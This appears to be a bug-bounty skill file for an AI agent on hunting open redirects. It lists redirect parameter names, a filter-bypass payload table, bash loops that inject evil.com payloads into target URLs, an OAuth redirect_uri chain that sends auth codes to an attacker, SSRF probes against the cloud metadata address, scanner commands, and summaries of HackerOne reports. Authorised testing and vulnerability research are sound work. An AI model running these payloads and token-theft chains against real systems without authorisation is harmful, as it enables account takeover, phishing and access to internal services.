---
name: hunt-open-redirect
description: Hunt Open Redirect — all types including low-impact, chained to OAuth token theft → ATO, phishing chains. URL parameter manipulation, JavaScript redirect, meta refresh, header injection. Use when hunting redirect bugs or building ATO chains.
sources: hackerone_public
report_count: 29
---

# HUNT-OPEN-REDIRECT — Open Redirect

## Crown Jewel Targets

Open redirect alone is Low. Chained to OAuth = Critical (ATO).

**Highest-value chains:**
- **Open redirect → OAuth auth code theft** — redirect_uri contains open redirect on trusted domain → auth code sent to attacker → ATO
- **Open redirect → phishing** — users trust the URL because it starts with target.com
- **Open redirect → SSRF escalation** — if redirect followed server-side → SSRF
- **Open redirect → session fixation** — force user to login endpoint with pre-set session

---

## Attack Surface Signals

```
?redirect=
?next=
?url=
?return=
?returnTo=
?continue=
?dest=
?destination=
?go=
?forward=
?location=
?target=
?redir=
?redirect_uri=
?callback=
?checkout_url=
?success_url=
?cancel_url=
?rurl=
?u=
?goto=
?r=
?failed=
?RelayState=
?redirect_to=
?state=
/logout?returnTo=
/login?next=
/sso?callback=
/_saml/sloRedirect/:provider?redirect=
```

---

## Bypass Table

| Technique | Payload |
|-----------|---------|
| Basic | `https://evil.com` |
| Protocol relative | `//evil.com` |
| Backslash bypass | `/\\evil.com` |
| At-sign confusion | `https://target.com@evil.com` |
| Double slash | `//evil.com/%2F..` |
| URL encoding | `%2Fevil.com` |
| Null byte | `evil.com%00target.com` |
| Whitespace | `evil.com%09` or `%20` |
| JavaScript URI | `javascript:window.location='https://evil.com'` |
| Data URI | `data:text/html,<script>window.location='https://evil.com'</script>` |
| Subdomain | `https://target.com.evil.com` |
| Fragment | `https://evil.com#.target.com` |
| Path traversal (refuzz a fix) | `/..//evil.com` · `/%2e%2e//evil.com` · `/..%2fevil.com` |
| Dot-segment warning bypass | append `/.` or `/..` to a trusted path |
| Param pollution | `?url=https://target.com&url=https://evil.com` |
| IDN / non-Latin host (filter bypass) | `https://नमस्ते.भारत` · punycode `https://xn--...` |
| Allowlist suffix abuse | `https://target.evil.com` (register `evil.com`, sub = trusted name) |
| Header injection | `X-Forwarded-Host: evil.com` |

---

## Step-by-Step Hunting Methodology

### Phase 1 — Discover Redirect Parameters
```bash
# Extract all redirect candidates from crawl
cat recon/$TARGET/urls.txt | gf redirect > recon/$TARGET/redirect-candidates.txt
wc -l recon/$TARGET/redirect-candidates.txt

# Less common param names
grep -E "(\?|&)(return|next|dest|go|forward|location|to|jump|target|out|link|logout)" \
  recon/$TARGET/urls.txt >> recon/$TARGET/redirect-candidates.txt
```

### Phase 2 — Basic Test
```bash
COLLAB="https://evil.com"
cat recon/$TARGET/redirect-candidates.txt | qsreplace "$COLLAB" | while read url; do
  LOC=$(curl -s -I --max-redirs 0 "$url" | grep -i "^location:")
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" --max-redirs 0 "$url")
  [ -n "$LOC" ] && echo "$STATUS | $LOC | $url"
done
```

### Phase 3 — Bypass Techniques
```bash
BASE_URL="https://$TARGET/redirect?url="
PAYLOADS=(
  "https://evil.com"
  "//evil.com"
  "/\\evil.com"
  "https://$TARGET@evil.com"
  "https://evil.com%23.$TARGET"
  "https://evil.com%09"
)
for P in "${PAYLOADS[@]}"; do
  LOC=$(curl -s -I --max-redirs 0 "${BASE_URL}${P}" | grep -i "^location:")
  echo "$P → $LOC"
done
```

### Phase 3b — DOM-based open redirect (client-side sink)
Server-side `Location:` grepping misses redirects that happen purely in JS. Source (`location.hash`/`location.search`/`document.referrer`) assigned to a navigation sink.
```bash
grep -rEn "location *=|location\.(href|assign|replace)\(|window\.open\(" recon/$TARGET/ --include="*.js" \
  | grep -iE "location\.(hash|search)|URLSearchParams|getParameter|referrer"
# Confirm in a browser (curl can't): open  https://$TARGET/page#https://evil.com  (or ?url=...)
# Common shape:  var u=new URLSearchParams(location.search).get('url'); location=u;
```
(PortSwigger: DOM-based open redirection.)

### Phase 4 — OAuth Chain Test
```bash
# If target has OAuth, check if redirect_uri accepts open redirect
grep -i "oauth\|authorize\|redirect_uri" recon/$TARGET/urls.txt | head -20

# Construct OAuth URL with open redirect as redirect_uri
# Normal: redirect_uri=https://target.com/callback
# Attack: redirect_uri=https://target.com/redirect?url=https://evil.com
OAUTH_URL="https://$TARGET/oauth/authorize"
curl -sv "$OAUTH_URL?response_type=code&client_id=CLIENT_ID&redirect_uri=https://$TARGET/redirect%3Furl%3Dhttps%3A%2F%2Fevil.com" 2>&1 | grep -i "location:"
```

### Phase 5 — Server-Side Redirect (SSRF escalation)
```bash
# If the app fetches the redirect target server-side (302 fetch follow)
curl -s "https://$TARGET/proxy?url=https://evil.com/redirect-to-169.254.169.254/latest/meta-data/"

# Or: if app makes HTTP request to the redirect destination
curl -s "https://$TARGET/fetch?url=http://169.254.169.254/latest/meta-data/" \
  -H "Cookie: $SESSION"
```

---

## Techniques From Disclosed Paid Reports (HackerOne)

**1. Refuzz every "fixed" redirect — denylist bypass via path-traversal & dot-segments.**
Patches typically blocklist `//` and `https://` literals but never normalize path traversal.
- lovable.dev: the original fix blocked known payloads; `/..//evil.com` (traversal + double slash) still escaped externally. Also try `/%2e%2e//evil.com`, `/..%2f%2fevil.com`, `/\/\evil.com`. [report 3599248](https://hackerone.com/reports/3599248)
- HackerOne external-link-warning: appending `/.` or `/..` to `https://hackerone.com/users/saml/sign_in*` bypassed the warning. [report 1139520](https://hackerone.com/reports/1139520)
- Grafana CVE-2025-4123: path-traversal in the public `/` redirect handler bypassed validation (chained → stored XSS → full-read SSRF). [report 3286945](https://hackerone.com/reports/3286945)
- Reddit: after the first fix, a sibling `failed` query param re-opened the redirect. [report 1257753](https://hackerone.com/reports/1257753) · [report 1285081](https://hackerone.com/reports/1285081)
- Rule: on any "fixed" redirect, re-test `..//`, encoded dots, an alternate param name, and param pollution (`?url=good&url=evil`).

**2. Allowlist boundary / suffix-match bypass.**
Validators using `startsWith`/`contains`/`endsWith` on a trusted string.
- Khan Academy: loose `.org` boundary check → attacker registers `evil.org`, sets subdomain `khanacademy` → `https://khanacademy.evil.org` passes. [report 1212337](https://hackerone.com/reports/1212337)
- Shopify (`www.shopify.dev`): bypassed with `@` → `https://www.shopify.dev@evil.com`. [report 842035](https://hackerone.com/reports/842035)
- Payload set: `https://trusted.com.evil.com` · `https://evil.com/trusted.com` · `https://evil.com?trusted.com` · `https://evil.com#trusted.com` · `https://trusted.com@evil.com`.

**3. IDN / non-Latin host to bypass character filters.**
8x8 `vcc-*.8x8.com/AGUI/`: the `subdomain` param filtered `[1-9]` and `[a-z]`; a Devanagari host `नमस्ते.भारत` bypassed the ASCII charset filter and redirected externally. Use IDN/punycode hosts whenever a filter whitelists only ASCII patterns. [report 2331473](https://hackerone.com/reports/2331473) ($100)

**4. Header-based open redirect — X-Forwarded-Host.**
App builds the absolute `Location:` from the Host / X-Forwarded-Host header.
- omise dashboard: `X-Forwarded-Host: evil.com` reflected into the redirect. [report 1479889](https://hackerone.com/reports/1479889)
- Rails HostAuthorization middleware (CVE-2021-22942 / CVE-2021-22881): crafted `X-Forwarded-Host` redirected victims. [report 1374512](https://hackerone.com/reports/1374512) · [report 1047447](https://hackerone.com/reports/1047447)
- Test: `curl -I https://target/path -H 'X-Forwarded-Host: evil.com'` → inspect `Location:`. Also `X-Host`, `X-Forwarded-Server`, duplicate `Host:` headers.

**5. SAML / SSO redirect params (RelayState, SLO redirect, OIDC, state).**
Auth flows carry their own redirect params that often skip host validation.
- Rocket.Chat `/_saml/sloRedirect/:provider?redirect=` reflected straight into `Location:` (fixed v8.4.0). [report 3418031](https://hackerone.com/reports/3418031)
- Nextcloud user_saml `RelayState` → arbitrary redirect. [report 2263044](https://hackerone.com/reports/2263044)
- Nextcloud user_oidc login redirect. [report 2720030](https://hackerone.com/reports/2720030)
- Acronis OAuth `state` param used as redirect sink. [report 846389](https://hackerone.com/reports/846389)
- GitHub Enterprise Server OAuth redirect_uri validation bypass (fixed 3.20.1/3.19.5/…). [report 3588801](https://hackerone.com/reports/3588801)
- Check `RelayState`, `redirect`, `state`, `sloRedirect`, `returnTo`, `redirect_uri` on every `/saml/*`, `/oidc/*`, `/oauth/*` endpoint.

**6. Chain through a trusted third-party redirector (whitelist laundering).**
When only "trusted" domains are allowed, abuse an open redirector hosted on one.
- avito `link.avito.ru`: allowed google.com → used google's own redirect to bounce to attacker. [report 956449](https://hackerone.com/reports/956449)
- Clario: Firebase Dynamic Links + leaked Google API key → shorten any URL under `/clario.co/` path → redirect anywhere. [report 1066410](https://hackerone.com/reports/1066410) ($300)
- Stripo: CSP whitelisted `*.firebaseapp.com` → host attacker iframe/redirect on Firebase. [report 1166766](https://hackerone.com/reports/1166766)
- Keep a list of known redirectors on big trusted domains (google.com, youtube.com, firebaseapp.com) to chain.

**7. Protocol / custom-scheme redirect → session-token theft (incl. mobile deeplinks).**
Redirect endpoint doesn't restrict the scheme.
- Streamlabs: `streamlabs.com/global/identity?popup=1&r=protocol://merch.streamlabs.com` redirected an authed user to an arbitrary protocol; a malicious app registering that scheme intercepts the access token → session takeover across streamlabs domains. Test `javascript:`, `data:`, custom `appscheme://`. [report 1178239](https://hackerone.com/reports/1178239) ($200)
- PayPal / Venmo Android: `push_notification_webview` deeplink + a buggy URL parser forwarded to an unvalidated endpoint → session data to attacker host. [report 424443](https://hackerone.com/reports/424443) · [report 401940](https://hackerone.com/reports/401940)
- Android WebView exported + browsable activities → JS injection + open any URL via a crafted intent/link. [report 2555949](https://hackerone.com/reports/2555949)
- Mobile: enumerate exported browsable activities and `appscheme://` deeplinks; any that take a URL param and load it in a WebView = redirect/token-leak.

**8. Open redirect in a password-reset link → token theft → ATO.**
Reset email embeds a path/host param controlling where the reset page lives; change it to an attacker host → the victim's browser delivers the reset token to the attacker.
- Mars: reset link carried a path parameter; modifying it delivered the reset token to an attacker domain → full ATO. [report 2341038](https://hackerone.com/reports/2341038)
- Pair with hunt-forgot-password / hunt-host-header. Highest-impact open-redirect chain after OAuth.

**9. Tabnabbing — `target=_blank` without `rel=noopener`.**
A link opens the attacker page in a new tab that keeps `window.opener`; attacker JS runs `window.opener.location='https://phish/'`, swapping the original tab for a credential-phish.
- HackerOne inbox and a changed link-open method. [report 1145563](https://hackerone.com/reports/1145563) ($500) · [report 1159398](https://hackerone.com/reports/1159398)
- PoC: host a page that sets `window.opener.location`; reach it from any target feature using `target=_blank`.

**10. Client-side redirect sinks bypass server-side scanners (meta-refresh / JS).**
Burp Repeater/Intruder followed a `<meta http-equiv=refresh>` redirect even with a non-HTML content-type/disposition, leaking the Referer. `<meta refresh>`, `window.location`, and `location.replace` never appear in a `Location:`-only scan — confirm in a real browser. [report 1541301](https://hackerone.com/reports/1541301) ($150)

**11. Rails `redirect_to` open-redirect (post-7.0 bypass).**
`redirect_to params[:url]` with the Rails 7.0 open-redirect protection could still be bypassed with a crafted URL (fixed 7.0.4.1). On Rails apps, grep for `redirect_to` taking user input and test protocol-relative + backslash payloads. [report 1865991](https://hackerone.com/reports/1865991) ($2400)

**12. Broken-link / expired-account hijacking.**
Same phishing impact, different root cause: a target-controlled profile/footer links to an expired social handle; re-register it and inherit the "verified" trust.
- Liberapay expired Twitter link on member/donation pages. [report 3721519](https://hackerone.com/reports/3721519)
- Scan target-controlled external links for dead/expired accounts and dangling handles.

---

## Automation
```bash
# openredirex
pip3 install openredirex
openredirex -l recon/$TARGET/redirect-candidates.txt -p evil.com

# nuclei
nuclei -u https://$TARGET -t redirect/ -severity medium,high

# gf + qsreplace
cat recon/$TARGET/urls.txt | gf redirect | qsreplace "https://evil.com" | \
  xargs -I{} curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" --max-redirs 0 {}
```

---

## Chain Table

| Open redirect finding | Chain to | Impact |
|----------------------|----------|--------|
| Any open redirect | OAuth redirect_uri bypass | Auth code theft → ATO |
| Any open redirect | Phishing URL with target domain | Social engineering |
| Server-side redirect | SSRF via followed redirect | Internal service access |
| Logout redirect | Session fixation | Force login with known session |
| Redirect in password-reset link | Reset token delivered to attacker host | ATO (Mars, 2341038) |
| `target=_blank` w/o noopener | Tabnabbing → credential phish | ATO (HackerOne, 1145563) |
| Protocol / custom-scheme redirect | Malicious app intercepts access token | Session takeover (Streamlabs, 1178239) |
| Open redirect (path traversal) | Stored XSS → full-read SSRF | RCE/internal read (Grafana CVE-2025-4123, 3286945) |
| Trusted-domain-only allowlist | Chain via 3rd-party redirector (google/firebase) | External redirect (avito 956449, Clario 1066410) |

---

## Validation

✅ Location header in response points to evil.com (your controlled domain)
✅ Browser follows redirect to attacker-controlled page

**Severity:**
- Redirect alone: Low (most programs)
- Chains to OAuth code theft → ATO: High/Critical
- Chains to phishing with brand name: Low-Medium
- Server-side → SSRF: High

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques and recent research. Fetch the URL when a technique looks directly applicable to a target.

### Do (Not) Follow the White Rabbit: Challenging the Myth of Harmless Open Redirection (2025)
- **What:** NDSS paper proving open redirects chain to serious impact in >40% of tested apps
- **When to use:** when a program marks open redirect as informational — use this for severity escalation arguments
- **Key insight:** open redirects chain to OAuth token theft, SSRF, phishing with legitimate SSL indicators, and CSP bypass; the paper provides concrete chain taxonomies and real-world statistics
- URL: https://www.ndss-symposium.org/ndss-paper/do-not-follow-the-white-rabbit-challenging-the-myth-of-harmless-open-redirection/

### Hangouts Chat: From Open Redirect to Code Execution (2018)
- **What:** Open redirect in Google Hangouts Chat escalated to RCE via Electron `nodeIntegration`
- **When to use:** targets running Electron desktop apps with internal redirect endpoints
- **Key insight:** open redirect in Electron app → redirect to `javascript:` or `data:` URI → full Node.js code execution on user's machine
- URL: https://blog.bentkowski.info/2018/07/vulnerability-in-hangouts-chat-aka-how.html
